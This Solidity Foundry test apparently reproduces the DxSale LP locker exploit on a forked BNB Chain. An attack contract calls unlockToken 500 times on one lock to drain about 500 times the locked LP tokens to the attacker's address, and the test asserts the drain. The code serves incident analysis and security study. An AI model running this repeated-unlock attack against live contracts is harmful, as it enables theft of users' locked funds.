// SPDX-License-Identifier: MIT
pragma solidity ^0.8.13;

import {Test} from "forge-std/Test.sol";
import {IERC20} from "forge-std/interfaces/IERC20.sol";

interface IDxSaleLocker {
    function unlockToken(uint256 tokenId) external;
}

// @KeyInfo - Total Lost : ~$7.3M from DxSale LP locker on BNB Chain
// Attack Tx : https://bscscan.com/tx/0x437b26887ba03c08b7541a86e8eeda5e92a9059244fcf814c721dc13f2c1b303
// Attacker : https://bscscan.com/address/0xC4574DDEF299e7E563971e200433e592EeaaFA69
// Vulnerable Contract : https://bscscan.com/address/0xEB3A9c56D963B971D320F889BE2fb8b59853E449
contract DxSaleTest is Test {
    uint256 internal constant FORK_BLOCK = 101_015_196;
    uint256 internal constant TX_TIMESTAMP = 1_780_012_999;
    string internal constant DEFAULT_BSC_RPC_URL = "https://bsc-mainnet.public.blastapi.io";

    address internal constant ATTACKER = 0xC4574DDEF299e7E563971e200433e592EeaaFA69;
    IDxSaleLocker internal constant LOCKER = IDxSaleLocker(0xEb3a9C56d963b971d320f889bE2fb8B59853e449);
    IERC20 internal constant LP_TOKEN = IERC20(0x180236948f6f9A30eB7bC3b794919DF151Bc3103);

    // Representative tx calldata args: tokenId=131, repeatCount=500, token=LP_TOKEN.
    uint256 internal constant TOKEN_ID = 131;
    uint256 internal constant REPEAT_COUNT = 500;
    uint256 internal constant LOCK_AMOUNT = 322_826_202_340_716_365;
    uint256 internal constant EXPECTED_DRAIN = LOCK_AMOUNT * REPEAT_COUNT;

    DxSaleAttackImplementation internal implementation;

    function setUp() public {
        vm.createSelectFork(vm.envOr("BSC_RPC_URL", DEFAULT_BSC_RPC_URL), FORK_BLOCK);
        vm.roll(FORK_BLOCK + 1);
        vm.warp(TX_TIMESTAMP);

        implementation = new DxSaleAttackImplementation();
        vm.etch(ATTACKER, abi.encodePacked(hex"ef0100", address(implementation)));

        vm.label(ATTACKER, "Attacker");
        vm.label(address(implementation), "Local attack implementation");
        vm.label(address(LOCKER), "DxSale locker");
        vm.label(address(LP_TOKEN), "Cake-LP BNBC/WBNB");
    }

    function testExploit() public {
        uint256 beforeLockerLp = LP_TOKEN.balanceOf(address(LOCKER));
        uint256 beforeAttackerLp = LP_TOKEN.balanceOf(ATTACKER);

        emit log_named_decimal_uint("[Begin] Locker LP", beforeLockerLp, 18);
        emit log_named_decimal_uint("[Begin] Attacker LP", beforeAttackerLp, 18);

        vm.prank(ATTACKER, ATTACKER);
        DxSaleAttackImplementation(ATTACKER).attack(TOKEN_ID, REPEAT_COUNT, address(LP_TOKEN));

        uint256 attackerProfit = LP_TOKEN.balanceOf(ATTACKER) - beforeAttackerLp;
        uint256 lockerDrain = beforeLockerLp - LP_TOKEN.balanceOf(address(LOCKER));

        emit log_named_decimal_uint("[End] Locker LP", LP_TOKEN.balanceOf(address(LOCKER)), 18);
        emit log_named_decimal_uint("[End] Attacker LP", LP_TOKEN.balanceOf(ATTACKER), 18);

        assertEq(attackerProfit, EXPECTED_DRAIN, "attacker LP profit drift");
        assertEq(lockerDrain, EXPECTED_DRAIN, "locker LP drain drift");
        assertGt(attackerProfit, LOCK_AMOUNT, "repeated unlock did not amplify the original lock");
    }
}

contract DxSaleAttackImplementation {
    IDxSaleLocker internal constant LOCKER = IDxSaleLocker(0xEb3a9C56d963b971d320f889bE2fb8B59853e449);

    function attack(uint256 tokenId, uint256 repeatCount, address expectedToken) external {
        require(expectedToken == 0x180236948f6f9A30eB7bC3b794919DF151Bc3103, "unexpected LP token");

        for (uint256 i; i < repeatCount; ++i) {
            LOCKER.unlockToken(tokenId);
        }
    }
}
